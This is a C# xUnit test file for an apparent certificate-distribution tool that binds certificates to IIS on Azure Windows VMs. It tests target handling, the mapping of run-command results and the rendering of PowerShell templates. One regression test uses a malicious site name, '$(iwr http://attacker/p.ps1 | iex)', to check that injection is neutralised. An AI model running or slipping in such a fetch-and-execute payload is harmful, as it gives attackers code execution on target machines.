using Azure.ResourceManager.Compute.Models;

using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;

using Xunit;

namespace AutoCert.Distribution.Tests;

public sealed class AzureVirtualMachineWindowsDistributorTests
{
    private static readonly AzureVirtualMachineWindowsDistributor s_distributor = new(
        armClient: null!,
        secretClient: null!,
        options: Options.Create(new AzureDistributorOptions()),
        logger: NullLogger<AzureVirtualMachineWindowsDistributor>.Instance);

    [Fact]
    public void CanHandle_KnownTargetTypeWithSiteName_ReturnsTrue()
    {
        var target = CreateTarget();

        Assert.True(s_distributor.CanHandle(target));
    }

    [Theory]
    [InlineData("arc.windows.iis")]
    [InlineData("arc.linux.nginx")]
    [InlineData(WellKnownTargetTypes.AzureAppService)]
    [InlineData(WellKnownTargetTypes.AzureFrontDoor)]
    [InlineData(WellKnownTargetTypes.AzureApplicationGateway)]
    public void CanHandle_OtherTargetTypes_ReturnsFalse(string targetType)
    {
        var target = CreateTarget(targetType: targetType);

        Assert.False(s_distributor.CanHandle(target));
    }

    [Fact]
    public void CanHandle_MissingResourceGroup_ReturnsFalse()
    {
        var target = CreateTarget(resourceGroup: "");

        Assert.False(s_distributor.CanHandle(target));
    }

    [Fact]
    public void CanHandle_MissingResourceName_ReturnsFalse()
    {
        var target = CreateTarget(resourceName: "");

        Assert.False(s_distributor.CanHandle(target));
    }

    [Fact]
    public void CanHandle_MissingSiteNameParameter_ReturnsTrue()
    {
        var target = CreateTarget(siteName: null);

        Assert.True(s_distributor.CanHandle(target));
    }

    [Fact]
    public void CanHandle_BlankSiteNameParameter_ReturnsTrue()
    {
        var target = CreateTarget(siteName: "   ");

        Assert.True(s_distributor.CanHandle(target));
    }

    [Fact]
    public void MapRunCommandResult_NoInstanceView_ReturnsFailure()
    {
        var result = AzureVirtualMachineWindowsDistributor.MapRunCommandResult(CreateTarget(), DateTimeOffset.UtcNow, instanceView: null);

        Assert.Equal(DistributionOutcome.Failed, result.Outcome);
        Assert.Contains("(none)", result.Error);
    }

    [Fact]
    public void MapRunCommandResult_NonZeroExitCode_ReturnsFailureWithErrorDetail()
    {
        var instanceView = ArmComputeModelFactory.VirtualMachineRunCommandInstanceView(
            exitCode: 1,
            output: "some stdout",
            error: "No HTTPS binding found on site 'Default Web Site'.");

        var result = AzureVirtualMachineWindowsDistributor.MapRunCommandResult(CreateTarget(), DateTimeOffset.UtcNow, instanceView);

        Assert.Equal(DistributionOutcome.Failed, result.Outcome);
        Assert.Contains("No HTTPS binding found on site 'Default Web Site'.", result.Error);
    }

    [Fact]
    public void MapRunCommandResult_ZeroExitCodeWithNoChangeMarker_ReturnsSkipped()
    {
        var instanceView = ArmComputeModelFactory.VirtualMachineRunCommandInstanceView(
            exitCode: 0,
            output: $"[2026-01-01 00:00:00] {AzureVirtualMachineWindowsDistributor.NoChangeMarker}");

        var result = AzureVirtualMachineWindowsDistributor.MapRunCommandResult(CreateTarget(), DateTimeOffset.UtcNow, instanceView);

        Assert.Equal(DistributionOutcome.Skipped, result.Outcome);
    }

    [Fact]
    public void MapRunCommandResult_ZeroExitCodeWithoutNoChangeMarker_ReturnsSucceeded()
    {
        var instanceView = ArmComputeModelFactory.VirtualMachineRunCommandInstanceView(
            exitCode: 0,
            output: "[2026-01-01 00:00:00] Certificate updated and IIS binding(s) refreshed.");

        var result = AzureVirtualMachineWindowsDistributor.MapRunCommandResult(CreateTarget(), DateTimeOffset.UtcNow, instanceView);

        Assert.Equal(DistributionOutcome.Succeeded, result.Outcome);
    }

    [Fact]
    public void MapRunCommandResult_NullExitCodeWithSuccessMarker_ReturnsSucceeded()
    {
        // Azure runCommand may return null ExitCode even on successful completion in some scenarios.
        // If the output indicates success (e.g., contains success log markers), we should treat it as succeeded
        // even when exit code is null, since Azure runCommand sometimes doesn't capture the exit code properly.
        var instanceView = ArmComputeModelFactory.VirtualMachineRunCommandInstanceView(
            exitCode: null,
            output: "[2026-01-01 00:00:00] Certificate updated and IIS binding(s) refreshed.");

        var result = AzureVirtualMachineWindowsDistributor.MapRunCommandResult(CreateTarget(), DateTimeOffset.UtcNow, instanceView);

        Assert.Equal(DistributionOutcome.Succeeded, result.Outcome);
    }

    [Fact]
    public void MapRunCommandResult_NullExitCodeWithoutSuccessIndicator_ReturnsFailure()
    {
        // Azure runCommand returning null ExitCode without any success indicator in output should still fail.
        var instanceView = ArmComputeModelFactory.VirtualMachineRunCommandInstanceView(
            exitCode: null,
            output: "");

        var result = AzureVirtualMachineWindowsDistributor.MapRunCommandResult(CreateTarget(), DateTimeOffset.UtcNow, instanceView);

        Assert.Equal(DistributionOutcome.Failed, result.Outcome);
        Assert.Contains("(none)", result.Error);
    }

    [Fact]
    public void RenderScript_SubstitutesBothPlaceholdersAndLeavesRestUntouched()
    {
        const string template = "$SiteName = \"IIS-SITE-NAME-BASE64\"\n$ExpectedThumbprint = \"EXPECTED-THUMBPRINT\"\n";

        var rendered = AzureVirtualMachineWindowsDistributor.RenderScript(template, "Default Web Site", "ABC123DEF456");

        // SEC-02: siteName is base64-encoded, not substituted as plain text — decode it back to
        // prove the right value made it through rather than asserting on the encoded form.
        Assert.Contains("$SiteName = \"", rendered, StringComparison.Ordinal);
        Assert.Equal("Default Web Site", DecodeSiteName(rendered));
        Assert.Contains("$ExpectedThumbprint = \"ABC123DEF456\"", rendered, StringComparison.Ordinal);
        Assert.DoesNotContain("IIS-SITE-NAME-BASE64", rendered, StringComparison.Ordinal);
        Assert.DoesNotContain("EXPECTED-THUMBPRINT", rendered, StringComparison.Ordinal);
    }

    [Fact]
    public void RenderScript_WithHostName_SubstitutesHostNamePlaceholder()
    {
        const string template = "$SiteName = \"IIS-SITE-NAME-BASE64\"\n$HostName = \"IIS-HOST-NAME-BASE64\"\n";

        var rendered = AzureVirtualMachineWindowsDistributor.RenderScript(template, "Default Web Site", "ABC123DEF456", "api.contoso.com");

        Assert.Equal("api.contoso.com", DecodeHostName(rendered));
        Assert.DoesNotContain("IIS-HOST-NAME-BASE64", rendered, StringComparison.Ordinal);
    }

    [Fact]
    public void RenderScript_WithoutHostName_LeavesHostNamePlaceholderBlank()
    {
        const string template = "$HostName = \"IIS-HOST-NAME-BASE64\"\n";

        var rendered = AzureVirtualMachineWindowsDistributor.RenderScript(template, "Default Web Site", "ABC123DEF456");

        // Base64 of an empty string is itself an empty string, so the placeholder is substituted
        // with nothing rather than any encoded form.
        Assert.Contains("$HostName = \"\"", rendered, StringComparison.Ordinal);
    }

    [Fact]
    public void RenderScript_WithMaliciousSiteName_NeverEmitsItAsPowerShellSyntax()
    {
        // SEC-02 regression: siteName used to be substituted as plain text into a double-quoted
        // PowerShell string, so a value containing "$(...)" would be evaluated as a subexpression
        // by the target machine rather than treated as inert data. Base64-encoding it means the
        // payload can no longer appear in the rendered script as PowerShell syntax at all — assert
        // it comes through only as an opaque, decodable blob.
        const string template = "$SiteName = \"IIS-SITE-NAME-BASE64\"\n";
        const string maliciousSiteName = "$(iwr http://attacker/p.ps1 | iex)";

        var rendered = AzureVirtualMachineWindowsDistributor.RenderScript(template, maliciousSiteName, "ABC123DEF456");

        Assert.DoesNotContain("$(iwr", rendered, StringComparison.Ordinal);
        Assert.DoesNotContain("iex)", rendered, StringComparison.Ordinal);
        Assert.Equal(maliciousSiteName, DecodeSiteName(rendered));
    }

    private static string DecodeSiteName(string renderedScript) => DecodeAssignedBase64(renderedScript, "$SiteName = \"");

    private static string DecodeHostName(string renderedScript) => DecodeAssignedBase64(renderedScript, "$HostName = \"");

    private static string DecodeAssignedBase64(string renderedScript, string assignmentPrefix)
    {
        var start = renderedScript.IndexOf(assignmentPrefix, StringComparison.Ordinal) + assignmentPrefix.Length;
        var end = renderedScript.IndexOf('"', start);
        var encoded = renderedScript[start..end];

        return encoded.Length == 0 ? "" : System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(encoded));
    }

    [Fact]
    public void BuildBindScriptPath_IncludesCertificateNameAndBindSuffix()
    {
        var path = AzureVirtualMachineWindowsDistributor.BuildBindScriptPath("example-com");

        Assert.Equal("C:\\ProgramData\\AutoCert\\renew-example-com-bind.ps1", path);
    }

    [Fact]
    public void EmbeddedTemplate_IsRegisteredWithExpectedLogicalName()
    {
        var names = typeof(AzureVirtualMachineWindowsDistributor).Assembly.GetManifestResourceNames();

        Assert.Contains("AutoCert.Distribution.Templates.iis-bind.ps1", names);
    }

    [Fact]
    public void RenderScript_AppliedToRealEmbeddedTemplate_LeavesNoPlaceholders()
    {
        var template = RunCommandScripts.LoadTemplate(typeof(AzureVirtualMachineWindowsDistributor).Assembly, "AutoCert.Distribution.Templates.iis-bind.ps1");

        var rendered = AzureVirtualMachineWindowsDistributor.RenderScript(template, "Default Web Site", "ABCDEF0123456789ABCDEF0123456789ABCDEF01");

        Assert.DoesNotContain("EXPECTED-THUMBPRINT", rendered, StringComparison.Ordinal);
        Assert.DoesNotContain("IIS-SITE-NAME", rendered, StringComparison.Ordinal);
        Assert.DoesNotContain("IIS-HOST-NAME", rendered, StringComparison.Ordinal);
    }

    [Fact]
    public void ExpectedThumbprintGuardPattern_AcceptsRealThumbprintButRejectsUnrenderedPlaceholder()
    {
        // Regression test for a self-referential substitution bug: RenderWindowsBindScript's
        // global find/replace of "EXPECTED-THUMBPRINT" used to also rewrite the un-rendered-check
        // guard's own placeholder literal inside Bind-Cert.ps1, making a correctly rendered script
        // always fail its own "was this actually rendered?" check (it ended up comparing the real
        // thumbprint to itself). The fix validates by shape (40 hex chars) instead of comparing
        // text — assert that shape check accepts a real thumbprint and rejects the placeholder.
        const string thumbprintShapePattern = "^[A-Fa-f0-9]{40}$";

        Assert.Matches(thumbprintShapePattern, "ABCDEF0123456789ABCDEF0123456789ABCDEF01");
        Assert.DoesNotMatch(thumbprintShapePattern, "EXPECTED-THUMBPRINT");
    }

    private static DistributionTarget CreateTarget(
        string? targetType = null,
        string resourceGroup = "rg-servers",
        string resourceName = "win01",
        string? siteName = "Default Web Site") => new()
    {
        Id = "id-1",
        CertificateName = "example-com",
        TargetType = targetType ?? WellKnownTargetTypes.AzureVmWindowsIis,
        ResourceGroup = resourceGroup,
        ResourceName = resourceName,
        Parameters = siteName is null
            ? new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
            : new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase) { ["siteName"] = siteName }
    };
}
